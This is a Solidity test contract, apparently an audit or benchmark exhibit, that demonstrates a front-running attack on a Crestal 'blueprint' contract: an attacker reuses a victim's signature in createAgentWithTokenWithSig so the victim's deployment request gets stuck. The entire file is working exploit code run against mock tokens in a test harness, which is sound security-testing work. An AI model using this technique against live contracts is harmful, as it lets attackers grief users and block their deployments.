// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_225_L03_r1 is ExhibitHarness {
    uint256 internal constant PK = 0xA11CE;
    string internal constant PROP = "proposal";
    string internal constant URL = "app.crestal.network";

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        address victim = vm.addr(PK);
        mockToken.mint(victim, 1000e18);

        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _sign(bytes32 pid, string memory prop, string memory url) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _beforeProbe(address victim) private {
        bytes32 pidBefore = keccak256("before");
        vm.prank(victim);
        bytes32 reqBefore = blueprint.createProjectIDAndDeploymentRequest(pidBefore, PROP, URL);

        vm.prank(workerAddress);
        bool okBefore = _probe(
            "worker_submit",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidBefore, reqBefore)
        );
        assertTrue(okBefore, "before probe failed");
    }

    function exploit() internal override {
        _setup();

        address victim = vm.addr(PK);
        address attacker = address(0xBEEF);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        _beforeProbe(victim);

        bytes32 pid = projectId;
        bytes memory sig = _sign(pid, PROP, URL);

        vm.prank(attacker);
        bytes32 req = blueprint.createAgentWithTokenWithSig(
            pid, PROP, address(0), URL, address(mockToken), sig
        );

        vm.prank(workerAddress);
        bool okAfter = _probe(
            "worker_submit",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req)
        );
        assertFalse(okAfter, "deployment request was not stuck");
    }
}
